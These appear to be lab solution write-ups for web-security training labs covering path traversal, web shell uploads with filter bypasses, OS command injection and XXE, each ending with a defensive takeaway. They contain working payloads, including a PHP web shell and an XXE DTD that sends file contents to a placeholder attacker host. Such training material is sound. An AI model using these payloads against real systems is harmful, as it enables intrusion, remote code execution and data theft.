### [PS-PT-01] File path traversal, simple case

**Scenario:** The application serves static product images through an endpoint that takes a filename parameter and concatenates it directly onto a fixed base directory, with no sanitisation of directory-traversal sequences.

**Solution:**

1. Browse the shop application and open any product image; note the endpoint, e.g. `/image?filename=58.jpg`.
2. In Burp Repeater, replace the filename value with a traversal sequence climbing to the filesystem root and requesting `/etc/passwd`.

```http
GET /image?filename=../../../etc/passwd HTTP/1.1
Host: target.web-security-academy.net


```

3. Confirm the response body contains the real contents of `/etc/passwd` (`root:x:0:0:root:/root:/bin/bash`, etc.), not just a changed status code.

> **Key Takeaway:** A file-serving parameter that is concatenated onto a base path without canonicalisation or an allow-list lets an attacker read any file the web server process can access. The fix is to resolve the final path and verify it still starts inside the intended base directory, rejecting anything that does not.

---

### [PS-PT-02] File path traversal, traversal sequences stripped non-recursively

**Scenario:** The same image endpoint strips `../` sequences from the filename, but only once, not recursively — so a nested sequence leaves a working one behind after the single strip pass.

**Solution:**

1. Send the simple payload from PS-PT-01 first; confirm it now returns the image-not-found error instead of file content — the naive filter is active.
2. In Burp Repeater, nest the traversal sequence so that removing the inner `../` once still leaves a valid `../` behind:

```http
GET /image?filename=....//....//....//etc/passwd HTTP/1.1
Host: target.web-security-academy.net


```

3. Confirm `/etc/passwd` renders, proving the single-pass strip left `../` intact after processing `....//`.

> **Key Takeaway:** String-replacement filters that run only once are trivially bypassed by nesting the forbidden sequence inside itself. Sanitisation must be applied recursively until no further change occurs, or — far more reliably — replaced with canonical path resolution plus an allow-list check.

---

### [PS-PT-03] File path traversal, traversal sequences stripped with superfluous URL-decode

**Scenario:** The filter strips literal `../` sequences, but the framework performs an additional URL-decode pass after the filter already ran, so a payload encoded twice survives the filter and is decoded into a working sequence afterward.

**Solution:**

1. Confirm the plain and singly-encoded payloads are both blocked or stripped.
2. Double URL-encode the traversal sequence (`%` becomes `%25`, so `%2e` becomes `%252e`):

```http
GET /image?filename=%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd HTTP/1.1
Host: target.web-security-academy.net


```

3. Confirm the response contains `/etc/passwd`'s content — the filter saw harmless-looking `%252e` sequences, and only the framework's later, superfluous decode pass turned them into real `../`.

> **Key Takeaway:** Validating input before a framework's own decoding step (instead of after) creates a mismatch an attacker can exploit with an extra layer of encoding. Validation must run on the fully decoded, canonical value the application will actually use.

---

### [PS-PT-04] File path traversal, validation of start of path

**Scenario:** The application validates that the resulting path starts with the expected base image directory, but performs that check on the raw concatenated string before resolving `../` sequences — so a payload that starts with the expected prefix, then climbs back out, still passes.

**Solution:**

1. Confirm a bare `../../../etc/passwd` is rejected because it does not start with the expected prefix.
2. Prefix the payload with the real base directory, then climb back out of it:

```http
GET /image?filename=/var/www/images/../../../etc/passwd HTTP/1.1
Host: target.web-security-academy.net


```

3. Confirm `/etc/passwd` renders — the string-prefix check passed because the literal text starts with `/var/www/images/`, even though the resolved path ends up entirely outside it.

> **Key Takeaway:** A "starts with" check on an unresolved path string is not equivalent to confirming the final, canonical path stays inside the intended directory. Always resolve the path first (e.g. `realpath`) and compare *that* result against the allowed base directory.

---

### [PS-PT-05] File path traversal, validation of file extension with null byte bypass

**Scenario:** The application requires the supplied filename to end in `.png`, intending to restrict reads to image files, but the underlying file-access function (written in C) truncates the string at a null byte before the extension check is bypassed by the trailing characters.

**Solution:**

1. Confirm a traversal payload without a trailing `.png` is rejected by the extension check.
2. Append a URL-encoded null byte followed by the required extension so the check sees `.png` at the end of the string, but the underlying file read stops at the null byte:

```http
GET /image?filename=../../../etc/passwd%00.png HTTP/1.1
Host: target.web-security-academy.net


```

3. Confirm `/etc/passwd` content renders — the validation layer saw a string ending in `.png`, while the OS-level file read truncated at `%00` and opened `/etc/passwd` itself.

> **Key Takeaway:** This bypass only affects legacy PHP (pre-5.3.4) and similarly old native file APIs where the high-level string check and the low-level file-open call disagree about where the string ends. It is now largely historical, but still worth one quick try given how cheap the payload is.

---

### [PS-FU-01] Remote code execution via web shell upload

**Scenario:** A profile-picture upload feature accepts any file extension with no server-side validation at all, and files are stored in a web-accessible directory that executes PHP.

**Solution:**

1. Create a minimal PHP web shell locally:

```php
<?php echo system($_GET['cmd']); ?>
```

2. Submit it through the upload form with a `.php` extension; Burp Repeater shows the multipart request:

```http
POST /my-account/avatar HTTP/1.1
Host: target.web-security-academy.net
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

------WebKitFormBoundary
Content-Disposition: form-data; name="avatar"; filename="shell.php"
Content-Type: application/x-php

<?php echo system($_GET['cmd']); ?>
------WebKitFormBoundary--

```

3. Note the stored path from the response (commonly `/files/avatars/shell.php`), then request it with a command:

```http
GET /files/avatars/shell.php?cmd=id HTTP/1.1
Host: target.web-security-academy.net


```

4. Confirm the response contains real command output (`uid=...`), not just the file's own static content.

> **Key Takeaway:** Any upload feature that stores a file with an attacker-chosen extension, in a directory the web server executes, is unrestricted remote code execution. Validation must happen server-side, on both extension and content, and execution should be disabled entirely in upload directories.

---

### [PS-FU-02] Web shell upload via Content-Type restriction bypass

**Scenario:** The upload endpoint checks the submitted `Content-Type` header and rejects anything other than recognised image types, but does not verify the file's actual extension or content against that claim.

**Solution:**

1. Attempt the plain PHP shell upload from PS-FU-01 with `Content-Type: application/x-php`; confirm it is rejected.
2. In Burp Repeater, keep the `.php` filename and payload, but change only the declared `Content-Type` to a trusted image value:

```http
------WebKitFormBoundary
Content-Disposition: form-data; name="avatar"; filename="shell.php"
Content-Type: image/jpeg

<?php echo system($_GET['cmd']); ?>
------WebKitFormBoundary--

```

3. Confirm the upload now succeeds, and the stored `.php` file still executes when requested with `?cmd=id`.

> **Key Takeaway:** A client-supplied `Content-Type` header is not evidence of a file's real type or safety — it must never be the sole validation layer. Server-side content inspection (magic bytes, image re-encoding) and extension allow-listing are both still required.

---

### [PS-FU-03] Web shell upload via path traversal

**Scenario:** The upload directory itself disables script execution, but the server does not sanitise directory-traversal sequences inside the submitted filename, allowing a stored file to land outside the execution-blocked directory.

**Solution:**

1. Confirm a plain `.php` upload is stored but served as plain text/static content (execution is blocked in that directory).
2. In Burp Repeater, use a traversal sequence inside the `filename` field to target the main web root instead of the restricted upload folder:

```http
------WebKitFormBoundary
Content-Disposition: form-data; name="avatar"; filename="../../../shell.php"
Content-Type: image/jpeg

<?php echo system($_GET['cmd']); ?>
------WebKitFormBoundary--

```

3. Request the shell at the new, unrestricted location and confirm command output.

> **Key Takeaway:** A security control (execution-blocked directory) that relies on physical file location only works if the filename itself cannot escape that location. User-supplied filenames must be canonicalised and stripped of traversal sequences before being used in a file-write operation.

---

### [PS-FU-04] Web shell upload via extension blacklist bypass

**Scenario:** The server blacklists a handful of well-known dangerous extensions (`.php`, `.php3`, `.php4`, `.php5`), but the upload directory is Apache-configured and honours a user-uploaded `.htaccess` file, which is not itself on the blacklist.

**Solution:**

1. Confirm every common PHP extension is rejected by the blacklist.
2. Upload a `.htaccess` file that registers an uncommon, non-blacklisted extension as executable PHP for the directory:

```apacheconf
AddType application/x-httpd-php .jpg
```

3. Upload the web shell under that now-executable extension:

```http
------WebKitFormBoundary
Content-Disposition: form-data; name="avatar"; filename="shell.jpg"
Content-Type: image/jpeg

<?php echo system($_GET['cmd']); ?>
------WebKitFormBoundary--

```

4. Request `shell.jpg?cmd=id` and confirm it now executes as PHP.

> **Key Takeaway:** A blacklist can only ever cover known-dangerous extensions; it cannot anticipate every mechanism (like `.htaccess` overrides) that can reclassify a "safe" extension as executable. Extension handling should be enforced at the web-server configuration level (deny execution in the upload directory entirely, `AllowOverride None`), not relied on from the application's blacklist alone.

---

### [PS-FU-05] Web shell upload via obfuscated file extension

**Scenario:** The blacklist check is case-sensitive and only strips a single, exact trailing extension, missing both case variation and trailing characters after the extension.

**Solution:**

1. Try `shell.PHP` (case variation) — if the blacklist comparison is case-sensitive, this already bypasses it on a case-insensitive filesystem/handler.
2. If that fails, try a trailing character the handler still treats as executable:

```http
------WebKitFormBoundary
Content-Disposition: form-data; name="avatar"; filename="shell.php%00.jpg"
Content-Type: image/jpeg
------WebKitFormBoundary--
```

```text
shell.php.    (trailing dot)
shell.php%20  (trailing space, URL-encoded)
```

3. Confirm the stored file still executes as PHP when requested directly.

> **Key Takeaway:** Extension validation implemented as a single exact-match string comparison misses an entire class of obfuscation — case variation, trailing null bytes, dots and spaces. Use an allow-list of exact, normalised extensions rather than trying to enumerate every obfuscated form of a blacklist.

---

### [PS-FU-06] Remote code execution via polyglot web shell upload

**Scenario:** The server performs a genuine content check — it verifies the uploaded file's magic bytes match a real image format — in addition to an extension allow-list that does accept a double extension.

**Solution:**

1. Confirm a plain PHP payload fails the magic-byte check (the server rejects it as "not a valid image").
2. Embed the PHP payload inside a real image's EXIF metadata instead of the raw file body, so the file itself remains a valid image:

```bash
exiftool -Comment='<?php echo system($_GET["cmd"]); ?>' original.jpg -o polyglot.jpg
```

3. Upload `polyglot.jpg` renamed with a double extension the server's allow-list accepts for execution purposes, e.g. `polyglot.php.jpg`, per the specific extension-handling quirk already confirmed on this target.
4. Request the stored file with `?cmd=id` and confirm the EXIF-embedded PHP code executes.

> **Key Takeaway:** A magic-byte check alone only confirms the file *starts* with valid image data — it says nothing about hidden payloads elsewhere in the file (metadata, trailing bytes). Combining a genuine content check with strict extension allow-listing (not accepting any double extension) closes both gaps at once.

---

### [PS-CMDi-01] OS command injection, simple case

**Scenario:** A "check stock" feature takes a product ID and store location, then shells out to a system utility to query stock levels, passing the location value unsanitised into the command line.

**Solution:**

1. Submit a normal stock-check request and observe the baseline response.
2. In Burp Repeater, append a command separator and a harmless command to the `storeId` parameter:

```http
POST /product/stock HTTP/1.1
Host: target.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

productId=1&storeId=1%20%26%26%20id
```

3. Confirm the response body contains the injected command's output (`uid=...`) alongside or instead of the expected stock data.

> **Key Takeaway:** Passing user input into a shell command, even inside what looks like a simple numeric or identifier field, allows full command execution if a separator character reaches the shell unsanitised. Avoid shell invocation entirely where possible (use language-native APIs instead of shelling out), or strictly allow-list the expected input format.

---

### [PS-CMDi-02] Blind OS command injection with time delays

**Scenario:** The same stock-check feature now returns an identical response regardless of the injected command — no output is reflected — so detection must rely on an observable side effect instead of response content.

**Solution:**

1. Confirm the in-band payload from PS-CMDi-01 produces no visible change in the response.
2. Inject a command that would delay the response only if execution occurred, and measure response time:

```http
POST /product/stock HTTP/1.1
Host: target.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

productId=1&storeId=1%20%26%26%20ping%20-c%2010%20127.0.0.1
```

3. Compare the response time (~10 seconds) against a baseline request without the injected delay; a consistent, reproducible delay confirms blind execution.

> **Key Takeaway:** The absence of reflected output does not mean a command injection is absent — a deliberately observable side effect (time, in this case) is still a reliable oracle. Blind injection should be confirmed with a controlled, bounded delay and then handed to automation (commix) rather than extracted character-by-character by hand.

---

### [PS-CMDi-03] Blind OS command injection with output redirection

**Scenario:** The application serves static files from a world-readable directory, and the vulnerable feature's injected command executes with write permission to that directory — allowing command output to be redirected somewhere it can then be read back over HTTP.

**Solution:**

1. Confirm blind execution via the timing technique in PS-CMDi-02.
2. Redirect the output of a command to a file inside the known static directory:

```http
POST /product/stock HTTP/1.1
Host: target.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

productId=1&storeId=1%20%26%26%20whoami%20%3E%20/var/www/static/output.txt
```

3. Request the static file directly to read the redirected output:

```http
GET /static/output.txt HTTP/1.1
Host: target.web-security-academy.net


```

4. Confirm the file's content is the injected command's actual output (e.g. `www-data`).

> **Key Takeaway:** A blind command injection is not limited to yes/no timing confirmation when the environment offers a writable, web-reachable location — output redirection turns it into a practical, full-value extraction channel. Defensive controls should restrict both the shell invocation itself and the file-system permissions available to the process running it.

---

### [PS-XXE-01] Exploiting XXE to retrieve files

**Scenario:** A product stock-checker feature submits XML directly to the backend, which parses it with external entity resolution enabled by default, allowing a crafted `DOCTYPE` to read arbitrary local files.

**Solution:**

1. Intercept the normal stock-check XML request in Burp Repeater:

```http
POST /product/stock HTTP/1.1
Host: target.web-security-academy.net
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>
```

2. Add a `DOCTYPE` declaring an external entity pointing at a local file, and reference it in place of a normal value so it gets echoed back in the error or response:

```http
POST /product/stock HTTP/1.1
Host: target.web-security-academy.net
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
```

3. Confirm the response (or its error message) contains the target file's real content instead of a valid product ID.

> **Key Takeaway:** Any endpoint that parses XML with a standards-compliant default configuration is vulnerable to external entity resolution unless it is explicitly disabled. Disable DTD processing and external entity resolution at the parser level — this is a configuration fix, not an input-validation one.

---

### [PS-XXE-02] Exploiting XXE to perform SSRF

**Scenario:** The same XML-parsing endpoint is reachable, but the goal this time is to probe or interact with an internal-only service rather than read a local file.

**Solution:**

1. Confirm the classic file-read payload from PS-XXE-01 works.
2. Replace the `SYSTEM` identifier's target with an internal URL instead of a `file://` path:

```http
POST /product/stock HTTP/1.1
Host: target.web-security-academy.net
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [ <!ENTITY xxe SYSTEM "http://192.168.0.1:8080/admin"> ]>
<stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
```

3. Confirm the response reflects or errors with content from the internal service, demonstrating the external entity was resolved as an outbound request on the server's behalf.

> **Key Takeaway:** XXE is not limited to local file disclosure — the same `SYSTEM` entity mechanism can be pointed at any URL the vulnerable server itself can reach, turning the parser into an SSRF primitive capable of probing or interacting with otherwise-unreachable internal infrastructure.

---

### [PS-XXE-03] Blind XXE with out-of-band interaction via XML parameter entities

**Scenario:** The stock-check XML endpoint no longer reflects any entity value or error content back to the client, so confirmation and extraction both require an out-of-band channel instead.

**Solution:**

1. Confirm the classic in-band payload produces no observable difference in the response.
2. Host a malicious external DTD on a listener reachable from the target (on the exam network, a same-subnet host, not a public collaborator service):

```dtd
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://ATTACKER-LISTENER/?x=%file;'>">
%eval;
%exfil;
```

3. Submit a request referencing that external DTD via a parameter entity:

```http
POST /product/stock HTTP/1.1
Host: target.web-security-academy.net
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [ <!ENTITY % xxe SYSTEM "http://ATTACKER-LISTENER/evil.dtd"> %xxe; ]>
<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>
```

4. Check the listener's log for a follow-up request carrying the exfiltrated file content in its query string.

> **Key Takeaway:** Even a fully blind XXE, with no reflection and no visible error, can still exfiltrate data by chaining parameter entities through an externally-hosted DTD that the vulnerable parser is tricked into fetching and evaluating. This is also why parser hardening must disable *external* DTD loading entirely, not just suppress error messages.

---
